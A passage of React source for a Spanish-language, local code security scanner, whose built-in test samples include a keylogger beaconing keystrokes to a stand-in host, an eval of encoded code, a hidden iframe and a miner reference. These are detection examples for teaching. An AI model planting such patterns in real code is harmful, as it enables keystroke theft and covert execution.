import React, {lazy, Suspense, useEffect, useRef, useState} from 'react';
import {
  AlertTriangle,
  ArrowLeft,
  CheckCircle2,
  ChevronDown,
  FileSearch,
  OctagonAlert,
  RotateCcw,
  ShieldCheck,
  Trash2,
  Upload,
} from 'lucide-react';
import type {FileRiskReport} from '../lib/fileRiskInspector';

const FileRiskInspectorPanel = lazy(() =>
  import('./FileRiskInspectorPanel').then((m) => ({default: m.FileRiskInspectorPanel})),
);

const BINARY_MEDIA_EXT_RE = /\.(pdf|gif|png|jpe?g|webp|bmp|tiff?|ico)$/i;
import {ToolCosmicIcon} from './ToolCosmicIcon';
import type {AdaptiveLevel} from '../lib/adaptive';
import {formatLimitMb, getTextLimits, readFileTextInChunks} from '../lib/chunkedText';
import {getDoctorGuidanceConfig} from '../lib/curriculum';
import {
  classifyFileName,
  isOtherArchiveName,
  readEntryText,
  readZipFile,
} from '../lib/myFiles';
import {
  analyzeProjectBundle,
  analyzeProjectCode,
  buildComparisonMessage,
  CATEGORY_LABELS,
  type DoctorReport,
  type FindingCategory,
  type FindingSeverity,
  type TrafficLight,
} from '../lib/securityDoctor';
import {
  byteSize,
  formatBytes,
  type DoctorScanRecord,
  type DoctorState,
} from '../lib/storage';
import {SecurityPluginGuide} from './SecurityPluginGuide';
import {SecurityRolesPanel} from './SecurityRolesPanel';
import {TaskProgressBar, type WorkerTaskProgress} from './TaskProgressBar';
import {TermLink} from './TermModal';
import {isAbortError, runWorkerTask} from '../lib/workerRunner';
import type {DoctorWorkerPayload} from '../workers/doctor.worker';

interface SecurityDoctorViewProps {
  state: DoctorState;
  onChange: (next: DoctorState) => void;
  onBack: () => void;
  onOpenTermId?: (termId: string) => void;
  onScanComplete?: (errorsFixed: number) => void;
  level?: AdaptiveLevel;
}

// Límite adaptativo en SecurityDoctorView vía getTextLimits().doctorMaxBytes (6 MB escritorio / 3 MB móvil)

const SAMPLE_CODE = `<form action="http://mi-tienda.com/login">
  <input type="text" name="password" placeholder="Tu clave">
  <button type="submit">Entrar</button>
</form>
<a href="https://bit.ly/oferta" target="_blank">Ver oferta</a>
<script>
  const password = "123456";
  localStorage.setItem("token", password);
  document.getElementById("msg").innerHTML = location.search;
</script>`;

const SAMPLE_PLUGIN_CODE = `// Ejemplo con fallas del Plugin de Seguridad + IA
const isAdmin = true;
const captcha = Math.random() * 10;
const blockedIps = ["190.10.20.30"];
function blockIp(ip) { return blockedIps.includes(ip); }

app.post("/login", (req, res) => {
  if (!session) return true;
  res.json({ ok: true });
});

app.post("/ai-edit", (req, res) => {
  try {
    verifyUser(req);
  } catch (e) { next(); }
});

const obf = require("javascript-obfuscator");
const out = obf.obfuscate(process.env.SECRET_KEY);`;

const SAMPLE_API_MALWARE_CODE = `// Ejemplo con APIs externas y señales de malware oculto (SOLO PRUEBA)
fetch("https://api.ejemplo.com/v1/clientes");
const ws = new WebSocket("ws://servidor-externo.test/socket");
const hook = "https://discord.com/api/webhooks/123456789/tokenSecretoDePrueba";

// Posible código oculto o minero
const payload = atob("Y29uc29sZS5sb2coJ2hvbGEnKTs=");
eval(payload);
const oculto = String.fromCharCode(99, 109, 100, 46, 101, 120, 101);
document.write('<iframe src="https://sitio.test/ad" style="display:none"></iframe>');
const miner = "coinhive.min.js";
document.addEventListener("keydown", (e) => {
  navigator.sendBeacon("https://colector.test/keys", e.key);
});`;

const CHECKLIST_NAMES: ReadonlyArray<string> = [
  '1. Contraseñas débiles',
  '2. Formularios',
  '3. Enlaces / HTTP',
  '4. Datos personales',
  '5. Huecos comunes',
  '6. Plugin IA / HITL',
  '7. Detector de API',
  '8. Malware oculto',
];

function lightStyles(light: TrafficLight): {
  bg: string;
  text: string;
  label: string;
  meaning: string;
  Icon: React.ComponentType<{className?: string}>;
} {
  if (light === 'red') {
    return {
      bg: 'var(--danger-bg)',
      text: 'var(--danger-text)',
      label: 'Rojo · Grave',
      meaning: 'Hay riesgos importantes que conviene corregir primero.',
      Icon: OctagonAlert,
    };
  }
  if (light === 'yellow') {
    return {
      bg: 'var(--warning-bg)',
      text: 'var(--warning-text)',
      label: 'Amarillo · Ojo',
      meaning: 'Sin fallas graves, pero hay mejoras recomendadas.',
      Icon: AlertTriangle,
    };
  }
  return {
    bg: 'var(--success-bg)',
    text: 'var(--success-text)',
    label: 'Verde · Seguro',
    meaning: 'No se encontraron problemas en las 8 revisiones locales (no reemplaza un antivirus real).',
    Icon: CheckCircle2,
  };
}

export const SecurityDoctorView: React.FC<SecurityDoctorViewProps> = ({
  state,
  onChange,
  onBack,
  onOpenTermId,
  onScanComplete,
  level = 'basico',
}) => {
  const doctorGuidance = getDoctorGuidanceConfig(level);
  const fileInputRef = useRef<HTMLInputElement | null>(null);
  const reportRef = useRef<HTMLDivElement | null>(null);
  const examplesMenuRef = useRef<HTMLDivElement | null>(null);
  const [report, setReport] = useState<DoctorReport | null>(null);
  const [comparison, setComparison] = useState<string | null>(null);
  const [filter, setFilter] = useState<'all' | FindingSeverity | Extract<FindingCategory, 'api_detector' | 'malware_hidden'>>('all');
  const [uploadNotice, setUploadNotice] = useState<{type: 'ok' | 'error'; text: string} | null>(null);
  const [examplesOpen, setExamplesOpen] = useState(false);
  const [activeTab, setActiveTab] = useState<'analyze' | 'findings' | 'binary' | 'roles'>('analyze');
  const [binaryReport, setBinaryReport] = useState<FileRiskReport | null>(null);
  const [workerTask, setWorkerTask] = useState<WorkerTaskProgress | null>(null);
  const taskAbortRef = useRef<AbortController | null>(null);

  const cancelActiveTask = () => {
    taskAbortRef.current?.abort();
    taskAbortRef.current = null;
    setWorkerTask(null);
  };

  useEffect(() => {
    return () => {
      taskAbortRef.current?.abort();
    };
  }, []);

  useEffect(() => {
    if (!examplesOpen) return;
    const onKeyDown = (e: KeyboardEvent) => {
      if (e.key === 'Escape') setExamplesOpen(false);
    };
    const onPointerDown = (e: MouseEvent | TouchEvent) => {
      if (examplesMenuRef.current && !examplesMenuRef.current.contains(e.target as Node)) {
        setExamplesOpen(false);
      }
    };
    document.addEventListener('keydown', onKeyDown);
    document.addEventListener('mousedown', onPointerDown);
    document.addEventListener('touchstart', onPointerDown);
    return () => {
      document.removeEventListener('keydown', onKeyDown);
      document.removeEventListener('mousedown', onPointerDown);
      document.removeEventListener('touchstart', onPointerDown);
    };
  }, [examplesOpen]);

  const update = (patch: Partial<DoctorState>) => {
    onChange({...state, ...patch});
  };

  const commitReport = (result: DoctorReport, label: string, codeOverride?: string) => {
    const previousSame = state.history.find(
      (item) => item.label.toLowerCase() === label.toLowerCase(),
    );
    const previous = previousSame ?? state.history[0] ?? null;

    setComparison(buildComparisonMessage(result.totalIssues, previous ? previous.totalIssues : null));
    setReport(result);
    setFilter('all');
    setActiveTab('findings');

    const record: DoctorScanRecord = {
      id: `${Date.now()}`,
      label,
      redCount: result.redCount,
      yellowCount: result.yellowCount,
      totalIssues: result.totalIssues,
      light: result.light,
      createdAt: new Date().toLocaleDateString('es-CO'),
    };
    const nextHistory = [record, ...state.history].slice(0, 15);
    update({
      projectName: label,
      history: nextHistory,
      ...(codeOverride !== undefined ? {code: codeOverride} : {}),
    });
    const errorsFixed = previous ? Math.max(0, previous.totalIssues - result.totalIssues) : 0;
    onScanComplete?.(errorsFixed);

    window.requestAnimationFrame(() => {
      reportRef.current?.scrollIntoView({behavior: 'smooth', block: 'start'});
    });
  };

  const startWorkerAnalysis = async (
    payload: DoctorWorkerPayload,
    fallback: () => DoctorReport,
    signal: AbortSignal,
    baseProgress = 10,
    initialLabel = 'Analizando código en segundo plano...',
  ): Promise<DoctorReport> => {
    setWorkerTask({label: initialLabel, progress: baseProgress});
    return runWorkerTask<DoctorWorkerPayload, DoctorReport>({
      createWorker: () =>
        new Worker(new URL('../workers/doctor.worker.ts', import.meta.url), {
          type: 'module',
        }),
      payload,
      signal,
      fallback,
      onProgress: (pct, label) => {
        const mapped = Math.round(baseProgress + ((100 - baseProgress) * pct) / 100);
        setWorkerTask({
          label: label ?? initialLabel,
          progress: Math.min(99, mapped),
        });
      },
    });
  };

  const handleScan = async () => {
    if (!state.code.trim()) {
      setUploadNotice({type: 'error', text: 'Pega tu código o sube un archivo antes de revisar.'});
      window.setTimeout(() => setUploadNotice(null), 3000);
      return;
    }

    cancelActiveTask();
    const controller = new AbortController();
    taskAbortRef.current = controller;
    setUploadNotice(null);

    try {
      const result = await startWorkerAnalysis(
        {mode: 'single', code: state.code},
        () => analyzeProjectCode(state.code),
        controller.signal,
        15,
        'Analizando código en segundo plano...',
      );
      if (controller.signal.aborted) return;
      const label = state.projectName.trim() || 'Mi proyecto';
      commitReport(result, label);
    } catch (err) {
      if (isAbortError(err)) {
        setUploadNotice({type: 'error', text: 'Revisión cancelada.'});
      } else {
        setUploadNotice({type: 'error', text: 'No se pudo analizar el código.'});
      }
    } finally {
      if (taskAbortRef.current === controller) {
        taskAbortRef.current = null;
        setWorkerTask(null);
      }
    }
  };

  const handleFileUpload = async (e: React.ChangeEvent<HTMLInputElement>) => {
    const file = e.target.files?.[0];
    e.target.value = '';
    if (!file) return;

    const info = classifyFileName(file.name);

    // Nunca leer ni ejecutar archivos ejecutables o peligrosos
    if (info.kind === 'dangerous') {
      const blockedReport = analyzeProjectBundle([], [file.name]);
      setUploadNotice({
        type: 'error',
        text: `Alerta: "${file.name}" es ejecutable (${info.extension}). No se abre ni se ejecuta por seguridad.`,
      });
      commitReport(blockedReport, file.name);
      return;
    }

    // Analizar paquetes .zip, .rar, .7z y .tar sin descomprimirlos afuera
    const isOtherArchive = isOtherArchiveName(file.name);
    if (info.kind === 'zip' || isOtherArchive) {
      cancelActiveTask();
      const controller = new AbortController();
      taskAbortRef.current = controller;
      setUploadNotice({type: 'ok', text: `Revisando "${file.name}" localmente (APIs, malware oculto y ejecutables)...`});
      setWorkerTask({label: `Leyendo índice de ${file.name}...`, progress: 8});
      try {
        const zipRes = isOtherArchive
          ? await (await import('../lib/archiveReader')).readOtherArchiveFile(file)
          : await readZipFile(file);
        if (controller.signal.aborted) return;
        const codeEntries = zipRes.entries.filter((entry) => entry.kind === 'code').slice(0, 120);
        const blockedFiles = zipRes.entries
          .filter((entry) => entry.kind === 'dangerous')
          .map((entry) => entry.path);

        const readableFiles: Array<{path: string; content: string}> = [];
        const total = Math.max(1, codeEntries.length);
        for (let i = 0; i < codeEntries.length; i += 1) {
          if (controller.signal.aborted) {
            throw Object.assign(new Error('Cancelado'), {name: 'AbortError'});
          }
          const entry = codeEntries[i];
          setWorkerTask({
            label: `Extrayendo ${i + 1}/${codeEntries.length}: ${entry.name}`,
            progress: Math.round(12 + ((i + 1) / total) * 43),
          });
          try {
            const {text} = await readEntryText(entry);
            readableFiles.push({path: entry.path, content: text});
          } catch {
            // Ignorar entradas ilegibles sin detener la revisión.
          }
        }

        const bundleReport = await startWorkerAnalysis(
          {mode: 'bundle', files: readableFiles, blockedFiles},
          () => analyzeProjectBundle(readableFiles, blockedFiles),
          controller.signal,
          55,
          `Analizando ${readableFiles.length} archivos en segundo plano...`,
        );
        if (controller.signal.aborted) return;
        const warningTail = zipRes.warnings.length > 0 ? ` ${zipRes.warnings[0]}` : '';
        setUploadNotice({
          type: bundleReport.redCount > 0 ? 'error' : 'ok',
          text: `Paquete "${file.name}" analizado: ${readableFiles.length} archivos revisados, ${blockedFiles.length} ejecutables bloqueados y ${bundleReport.apiInventory.length} APIs detectadas.${warningTail}`,
        });
        commitReport(bundleReport, file.name);
      } catch (err) {
        if (isAbortError(err)) {
          setUploadNotice({type: 'error', text: `Revisión de "${file.name}" cancelada.`});
        } else {
          setUploadNotice({
            type: 'error',
            text: `No se pudo leer "${file.name}". Puede estar dañado o cifrado con contraseña.`,
          });
        }
      } finally {
        if (taskAbortRef.current === controller) {
          taskAbortRef.current = null;
          setWorkerTask(null);
        }
      }
      return;
    }

    // Inspeccionar PDF e imágenes en modo binario preventivo (sin ejecutar ni renderizar)
    if (BINARY_MEDIA_EXT_RE.test(file.name)) {
      setActiveTab('binary');
      setUploadNotice({type: 'ok', text: `Revisando "${file.name}" sin abrirlo ni mostrarlo...`});
      try {
        const {inspectBrowserFile} = await import('../lib/fileRiskInspector');
        const risk = await inspectBrowserFile(file);
        setBinaryReport(risk);
        setUploadNotice({
          type: risk.verdict === 'revisar' ? 'error' : 'ok',
          text: `"${file.name}": ${risk.verdictLabel}. Revisa los detalles aquí mismo.`,
        });
      } catch {
        setUploadNotice({type: 'error', text: `No se pudo revisar "${file.name}".`});
      }
      return;
    }

    const textLimits = getTextLimits();
    if (file.size > textLimits.doctorMaxBytes) {
      setUploadNotice({
        type: 'error',
        text: `El archivo pesa más de ${formatLimitMb(textLimits.doctorMaxBytes)} (límite ${textLimits.isMobile ? 'móvil' : 'escritorio'}). Sube un archivo de código más pequeño o en .zip.`,
      });
      return;
    }

    cancelActiveTask();
    const controller = new AbortController();
    taskAbortRef.current = controller;
    setWorkerTask({label: `Leyendo ${file.name}...`, progress: 5});

    try {
      const {text: content} = await readFileTextInChunks(file, {
        maxBytes: textLimits.doctorMaxBytes,
        signal: controller.signal,
        onProgress: (done, total) => {
          setWorkerTask({
            label: `Leyendo ${file.name}...`,
            progress: Math.round(5 + (done / Math.max(1, total)) * 45),
          });
        },
      });
      const singleReport = await startWorkerAnalysis(
        {mode: 'single', code: content, fileName: file.name},
        () => analyzeProjectCode(content, file.name),
        controller.signal,
        50,
        `Analizando ${file.name} en segundo plano...`,
      );
      if (controller.signal.aborted) return;
      setUploadNotice({
        type: singleReport.redCount > 0 ? 'error' : 'ok',
        text: `Archivo "${file.name}" revisado: ${singleReport.apiInventory.length} APIs detectadas y ${singleReport.totalIssues} hallazgos.`,
      });
      commitReport(singleReport, file.name, content);
    } catch (err) {
      if (isAbortError(err)) {
        setUploadNotice({type: 'error', text: `Revisión de "${file.name}" cancelada.`});
      } else {
        setUploadNotice({type: 'error', text: 'No se pudo leer el archivo. Prueba con HTML, CSS, JS, Python, PHP o .zip.'});
      }
    } finally {
      if (taskAbortRef.current === controller) {
        taskAbortRef.current = null;
        setWorkerTask(null);
      }
    }
  };

  const handleLoadSample = () => {
    update({projectName: 'Ejemplo de prueba', code: SAMPLE_CODE});
    setReport(null);
    setComparison(null);
    setUploadNotice(null);
  };

  const handleLoadPluginSample = () => {
    update({projectName: 'Ejemplo Plugin IA / HITL', code: SAMPLE_PLUGIN_CODE});
    setReport(null);
    setComparison(null);
    setUploadNotice(null);
  };

  const handleLoadApiMalwareSample = () => {
    update({projectName: 'Ejemplo API / Malware oculto', code: SAMPLE_API_MALWARE_CODE});
    setReport(null);
    setComparison(null);
    setUploadNotice(null);
  };

  const handleClear = () => {
    update({code: ''});
    setReport(null);
    setComparison(null);
    setUploadNotice(null);
  };

  const removeHistoryItem = (id: string) => {
    update({history: state.history.filter((item) => item.id !== id)});
  };

  const clearHistory = () => {
    update({history: []});
    setComparison(null);
  };

  const visibleFindings = report
    ? filter === 'all'
      ? report.findings
      : filter === 'api_detector' || filter === 'malware_hidden'
        ? report.findings.filter((f) => f.category === filter)
        : report.findings.filter((f) => f.severity === filter)
    : [];

  const apiFindingsCount = report
    ? report.findings.filter((f) => f.category === 'api_detector').length
    : 0;
  const malwareFindingsCount = report
    ? report.findings.filter((f) => f.category === 'malware_hidden').length
    : 0;

  return (
    <div className="mx-auto w-full max-w-6xl px-4 py-4 sm:px-6 sm:py-6">
      <div
        className="cosmic-header-banner flex flex-wrap items-center justify-between gap-3 rounded-2xl p-3.5 sm:px-5 sm:py-4"
        style={{'--cosmic-pos': '56% 40%'} as React.CSSProperties}
      >
        <div className="flex flex-wrap items-center gap-3">
          <button
            type="button"
            onClick={onBack}
            className="flex min-h-[44px] items-center gap-2 rounded-xl border px-3.5 text-sm font-medium whitespace-nowrap"
            style={{
              backgroundColor: 'var(--bg-surface)',
              borderColor: 'var(--border-hairline)',
              color: 'var(--text-primary)',
            }}
          >
            <ArrowLeft className="h-4 w-4 shrink-0" aria-hidden="true" />
            Inicio
          </button>
          <ToolCosmicIcon id="doctor" cosmicPos="52% 40%" sizeClass="h-12 w-12" />
          <h1 className="text-2xl font-bold tracking-tight sm:text-3xl" style={{color: 'var(--text-primary)'}}>
            Doctor de Seguridad
          </h1>
        </div>

        <div className="flex flex-wrap items-center gap-2">
          <div ref={examplesMenuRef} className="relative">
            <button
              type="button"
              onClick={() => setExamplesOpen((prev) => !prev)}
              aria-expanded={examplesOpen}
              aria-haspopup="menu"
              aria-controls="doctor-ejemplos-menu"
              className="flex min-h-[44px] items-center gap-2 rounded-xl border px-3.5 text-sm font-semibold whitespace-nowrap"
              style={{
                backgroundColor: examplesOpen ? 'var(--accent-soft)' : 'var(--bg-surface)',
                borderColor: examplesOpen ? 'var(--accent)' : 'var(--border-hairline)',
                color: examplesOpen ? 'var(--accent-text)' : 'var(--text-primary)',
              }}
            >
              <RotateCcw className="h-4 w-4 shrink-0" aria-hidden="true" />
              <span>Ver ejemplos</span>
              <ChevronDown
                className={`h-4 w-4 shrink-0 transition-transform ${examplesOpen ? 'rotate-180' : ''}`}
                aria-hidden="true"
              />
            </button>

            {examplesOpen && (
              <div
                id="doctor-ejemplos-menu"
                role="menu"
                aria-label="Ejemplos de prueba para el Doctor"
                className="calm-surface absolute top-full right-0 z-30 mt-2 w-60 rounded-2xl p-1.5 shadow-lg"
              >
                {([
                  ['Ejemplo básico', handleLoadSample, 'var(--text-primary)'],
                  ['Ejemplo IA / HITL', handleLoadPluginSample, 'var(--accent-text)'],
                  ['Ejemplo API / Malware', handleLoadApiMalwareSample, 'var(--accent-text)'],
                ] as const).map(([label, handler, color]) => (
                  <button
                    key={label}
                    type="button"
                    role="menuitem"
                    onClick={() => {
                      setExamplesOpen(false);
                      handler();
                    }}
                    className="flex min-h-[42px] w-full items-center rounded-xl px-3 text-left text-sm font-medium transition-colors hover:bg-[var(--bg-subtle)]"
                    style={{color}}
                  >
                    {label}
                  </button>
                ))}
              </div>
            )}
          </div>

          <button
            type="button"
            onClick={handleClear}
            className="flex min-h-[44px] items-center gap-2 rounded-xl border px-3.5 text-sm font-medium whitespace-nowrap"
            style={{
              backgroundColor: 'var(--bg-surface)',
              borderColor: 'var(--border-hairline)',
              color: 'var(--text-secondary)',
            }}
          >
            <Trash2 className="h-4 w-4 shrink-0" aria-hidden="true" />
            Limpiar
          </button>
        </div>
      </div>

      {/* Fila de resumen compacta (estilo consola Bolsa) */}
      <div className="mt-3 grid grid-cols-2 gap-2.5 sm:grid-cols-4">
        {[
          {
            label: 'Estado',
            value: report ? lightStyles(report.light).label.split(' · ')[0] : 'Listo',
            sub: report ? `${report.redCount} graves` : 'Sin escanear',
            accent: report ? lightStyles(report.light).text : 'var(--text-primary)',
          },
          {
            label: 'Hallazgos',
            value: report ? String(report.totalIssues) : '0',
            sub: report ? `${report.yellowCount} ojo` : '8 categorías',
            accent: report && report.redCount > 0 ? 'var(--danger-text)' : 'var(--accent-text)',
          },
          {
            label: 'APIs',
            value: report ? String(report.apiInventory.length) : '—',
            sub: report ? (report.apiInventory.length > 0 ? 'Usa red' : 'Offline') : 'Al revisar',
            accent: 'var(--text-primary)',
          },
          {
            label: 'Historial',
            value: String(state.history.length),
            sub: 'Guardado local',
            accent: 'var(--text-primary)',
          },
        ].map((kpi) => (
          <div
            key={kpi.label}
            className="calm-surface rounded-2xl px-3.5 py-2.5"
          >
            <p className="text-[11px] font-semibold" style={{color: 'var(--text-muted)'}}>
              {kpi.label}
            </p>
            <p className="font-code mt-0.5 text-lg font-bold tabular-nums" style={{color: kpi.accent}}>
              {kpi.value}
            </p>
            <p className="text-[11px]" style={{color: 'var(--text-secondary)'}}>
              {kpi.sub}
            </p>
          </div>
        ))}
      </div>

      {/* Pestañas de trabajo (un área visible a la vez) */}
      <nav
        role="tablist"
        aria-label="Módulos de Doctor de Seguridad"
        className="b3-hstrip mt-3 flex gap-1.5 rounded-2xl border p-1.5"
        style={{backgroundColor: 'var(--bg-subtle)', borderColor: 'var(--border-hairline)'}}
      >
        {(
          [
            {id: 'analyze', label: '1. Analizar'},
            {id: 'findings', label: report ? `2. Hallazgos (${report.totalIssues})` : '2. Hallazgos'},
            {id: 'binary', label: binaryReport ? '3. PDF / Imágenes (!)' : '3. PDF / Imágenes'},
            {id: 'roles', label: '4. Roles y guía'},
          ] as const
        ).map((tab) => {
          const active = activeTab === tab.id;
          return (
            <button
              key={tab.id}
              type="button"
              role="tab"
              aria-selected={active}
              onClick={() => setActiveTab(tab.id)}
              className="min-h-[42px] shrink-0 rounded-xl px-4 text-sm font-semibold whitespace-nowrap transition-colors"
              style={{
                backgroundColor: active ? 'var(--bg-surface)' : 'transparent',
                color: active ? 'var(--accent-text)' : 'var(--text-secondary)',
                border: active ? '1px solid var(--border-strong)' : '1px solid transparent',
              }}
            >
              {tab.label}
            </button>
          );
        })}
      </nav>

      {/* Pestaña 1: Analizar */}
      {activeTab === 'analyze' && (
      <section role="tabpanel" aria-label="Analizar código o archivo" className="calm-surface mt-4 rounded-3xl p-5 sm:p-6">
        <div className="mb-4 flex flex-wrap items-center justify-between gap-2 text-xs leading-relaxed sm:text-sm" style={{color: 'var(--text-secondary)'}}>
          <p className="max-w-2xl">
            Revisa código o <strong className="font-code">.zip</strong> en tu dispositivo, sin enviarlo a internet (no reemplaza un antivirus real).
          </p>
          {onOpenTermId && (
            <div className="flex flex-wrap items-center gap-1.5">
              <span className="text-xs font-medium" style={{color: 'var(--text-muted)'}}>En fácil:</span>
              <TermLink label="XSS" onClick={() => onOpenTermId('xss')} />
              <TermLink label="CSRF" onClick={() => onOpenTermId('csrf')} />
              <TermLink label="CORS" onClick={() => onOpenTermId('cors')} />
              <TermLink label="HTTPS" onClick={() => onOpenTermId('https')} />
            </div>
          )}
        </div>
        <div className="flex flex-wrap items-center justify-between gap-3">
          <button
            type="button"
            onClick={() => fileInputRef.current?.click()}
            className="flex min-h-[48px] items-center justify-center gap-2 rounded-xl border px-5 text-sm font-semibold whitespace-nowrap"
            style={{
              backgroundColor: 'var(--bg-canvas)',
              borderColor: 'var(--border-strong)',
              color: 'var(--text-primary)',
            }}
          >
            <Upload className="h-4 w-4 shrink-0" aria-hidden="true" />
            Subir archivo / .zip
          </button>
          <span className="font-code text-xs" style={{color: 'var(--text-muted)'}}>
            {formatBytes(byteSize(state.code))}
          </span>
          <input
            ref={fileInputRef}
            type="file"
            accept=".html,.htm,.css,.js,.mjs,.cjs,.jsx,.ts,.tsx,.json,.py,.php,.sh,.xml,.yaml,.yml,.sql,.txt,.env,.zip,.rar,.7z,.tar,.tgz,.tbz2,.txz,.gz,.bz2,.xz,.pdf,.gif,.png,.jpg,.jpeg,.webp,.bmp,.tif,.tiff,.ico,.exe,.apk,.bat,.cmd,.msi,.ps1,.vbs"
            onChange={handleFileUpload}
            className="hidden"
            aria-label="Subir archivo o paquete .zip para revisar"
          />
        </div>

        <div className="mt-4">
          <label
            htmlFor="doctor-code-input"
            className="mb-2 block text-sm font-semibold"
            style={{color: 'var(--text-primary)'}}
          >
            Pega aquí tu código HTML, CSS o JS
          </label>
          <textarea
            id="doctor-code-input"
            value={state.code}
            onChange={(e) => update({code: e.target.value})}
            placeholder="Pega tu código o toca 'Subir archivo / .zip' arriba..."
            rows={11}
            spellCheck={false}
            autoCapitalize="none"
            autoCorrect="off"
            className="font-code w-full resize-y rounded-2xl border p-4 text-sm leading-relaxed"
            style={{
              backgroundColor: 'var(--bg-code)',
              borderColor: 'var(--border-hairline)',
              color: 'var(--text-primary)',
            }}
          />
        </div>

        <div className="mt-4">
          <label
            htmlFor="doctor-project-name"
            className="mb-1.5 block text-sm font-semibold"
            style={{color: 'var(--text-primary)'}}
          >
            Nombre de tu archivo o proyecto
          </label>
          <input
            id="doctor-project-name"
            type="text"
            value={state.projectName}
            onChange={(e) => update({projectName: e.target.value})}
            placeholder="Ej: Mi página de inicio"
            className="min-h-[46px] w-full rounded-xl border px-3.5 text-sm sm:text-base"
            style={{
              backgroundColor: 'var(--bg-code)',
              borderColor: 'var(--border-hairline)',
              color: 'var(--text-primary)',
            }}
          />
        </div>

        <TaskProgressBar task={workerTask} onCancel={cancelActiveTask} className="mt-3" />

        {uploadNotice && (
          <p
            role="status"
            aria-live="polite"
            className="mt-3 rounded-xl px-4 py-2.5 text-sm font-medium"
            style={{
              backgroundColor: uploadNotice.type === 'ok' ? 'var(--success-bg)' : 'var(--danger-bg)',
              color: uploadNotice.type === 'ok' ? 'var(--success-text)' : 'var(--danger-text)',
            }}
          >
            {uploadNotice.text}
          </p>
        )}

        <button
          type="button"
          onClick={() => void handleScan()}
          disabled={Boolean(workerTask)}
          className="mt-5 flex min-h-[56px] w-full items-center justify-center gap-2.5 rounded-2xl px-6 text-base font-bold text-white transition-opacity hover:opacity-95 disabled:opacity-60 sm:text-lg"
          style={{backgroundColor: 'var(--accent)'}}
        >
          <ShieldCheck className="h-6 w-6 shrink-0" aria-hidden="true" />
          {workerTask ? 'Analizando...' : 'Revisar mi proyecto'}
        </button>

        <p className="mt-4 text-center text-xs leading-relaxed" style={{color: 'var(--text-muted)'}}>
          {CHECKLIST_NAMES.join(' · ')}
        </p>
      </section>
      )}

      {/* Pestaña 3: PDF / Imágenes */}
      {activeTab === 'binary' && (
        <div role="tabpanel" aria-label="Revisor de PDF e imágenes" className="mt-2">
          <Suspense
            fallback={
              <div className="calm-surface mt-3 rounded-2xl p-6 text-sm" style={{color: 'var(--text-secondary)'}}>
                Cargando revisor preventivo de archivos…
              </div>
            }
          >
            <FileRiskInspectorPanel externalReport={binaryReport} />
          </Suspense>
        </div>
      )}

      {/* Pestaña 2: Hallazgos */}
      {activeTab === 'findings' && !report && (
        <section role="tabpanel" aria-label="Sin hallazgos todavía" className="calm-surface mt-4 rounded-3xl p-6 text-center sm:p-8">
          <FileSearch className="mx-auto h-9 w-9" style={{color: 'var(--accent-text)'}} aria-hidden="true" />
          <h2 className="mt-3 text-lg font-bold" style={{color: 'var(--text-primary)'}}>
            Aún no has revisado ningún código
          </h2>
          <p className="mx-auto mt-1 max-w-md text-sm" style={{color: 'var(--text-secondary)'}}>
            Pega tu código o sube un archivo en «1. Analizar» para ver el semáforo, el Detector de API y los hallazgos aquí.
          </p>
          <button
            type="button"
            onClick={() => setActiveTab('analyze')}
            className="mt-4 inline-flex min-h-[44px] items-center rounded-xl px-5 text-sm font-semibold text-white"
            style={{backgroundColor: 'var(--accent)'}}
          >
            Ir a 1. Analizar
          </button>
        </section>
      )}

      {activeTab === 'findings' && report && (
        <section ref={reportRef} role="tabpanel" aria-label="Resultado de la revisión" className="mt-4 scroll-mt-24">
          {(() => {
            const st = lightStyles(report.light);
            const StatusIcon = st.Icon;
            return (
              <div
                className="rounded-3xl border p-6 sm:p-8"
                style={{
                  backgroundColor: st.bg,
                  borderColor: 'transparent',
                  color: st.text,
                }}
              >
                <div className="flex flex-col gap-4 sm:flex-row sm:items-center sm:justify-between">
                  <div className="flex items-start gap-4">
                    <StatusIcon className="mt-0.5 h-9 w-9 shrink-0" aria-hidden="true" />
                    <div>
                      <p className="text-sm font-semibold">Semáforo de revisión</p>
                      <h2 className="mt-0.5 text-2xl font-bold sm:text-3xl">{st.label}</h2>
                      <p className="mt-1.5 text-sm leading-relaxed sm:text-base">{report.summary}</p>
                  <p className="mt-2 text-xs font-semibold opacity-90">
                    {doctorGuidance.badgeLabel}: {doctorGuidance.description}
                  </p>
                    </div>
                  </div>

                  <div className="font-code flex shrink-0 items-center gap-5 text-sm font-semibold">
                    <span>Graves: {report.redCount}</span>
                    <span>Ojo: {report.yellowCount}</span>
                  </div>
                </div>

                {comparison && (
                  <p className="mt-5 border-t border-current/20 pt-4 text-sm font-semibold sm:text-base">
                    {comparison}
                  </p>
                )}
              </div>
            );
          })()}

          {/* Resumen del Detector de API */}
          <div className="calm-surface mt-5 rounded-3xl p-5 sm:p-6">
            <div className="flex flex-wrap items-center justify-between gap-2">
              <h3 className="text-base font-bold sm:text-lg" style={{color: 'var(--text-primary)'}}>
                Detector de API: {report.apiInventory.length > 0 ? `${report.apiInventory.length} ${report.apiInventory.length === 1 ? 'conexión detectada' : 'conexiones detectadas'}` : 'Sin APIs detectadas'}
              </h3>
              <span
                className="rounded-lg px-2.5 py-1 text-xs font-semibold"
                style={{
                  backgroundColor: report.apiInventory.length > 0 ? 'var(--warning-bg)' : 'var(--success-bg)',
                  color: report.apiInventory.length > 0 ? 'var(--warning-text)' : 'var(--success-text)',
                }}
              >
                {report.apiInventory.length > 0 ? 'Usa red / API' : 'Aparentemente offline'}
              </span>
            </div>
            <p className="mt-1 text-xs leading-relaxed sm:text-sm" style={{color: 'var(--text-secondary)'}}>
              Blue Codet no llama a ninguna API: solo revisa localmente el código que subiste o pegaste para avisarte si el proyecto se conecta afuera o trae señales de malware oculto.
            </p>
            {report.apiInventory.length > 0 && (
              <ul className="mt-3 grid grid-cols-1 gap-2 sm:grid-cols-2">
                {report.apiInventory.slice(0, 20).map((api, idx) => (
                  <li
                    key={`${api.kind}-${api.value}-${idx}`}
                    className="rounded-xl border px-3.5 py-2.5 text-xs"
                    style={{
                      backgroundColor: 'var(--bg-canvas)',
                      borderColor: 'var(--border-hairline)',
                    }}
                  >
                    <div className="flex flex-wrap items-center justify-between gap-1">
                      <span className="font-bold" style={{color: 'var(--text-primary)'}}>
                        {api.label}
                      </span>
                      <span
                        className="font-code"
                        style={{color: api.external ? 'var(--warning-text)' : 'var(--accent-text)'}}
                      >
                        {api.external ? 'Externa' : 'Local'} · L{api.line}
                      </span>
                    </div>
                    <p className="font-code mt-1 truncate" style={{color: 'var(--text-secondary)'}}>
                      {api.value}
                    </p>
                    {api.filePath && (
                      <p className="mt-0.5 truncate text-[11px]" style={{color: 'var(--text-muted)'}}>
                        {api.filePath}
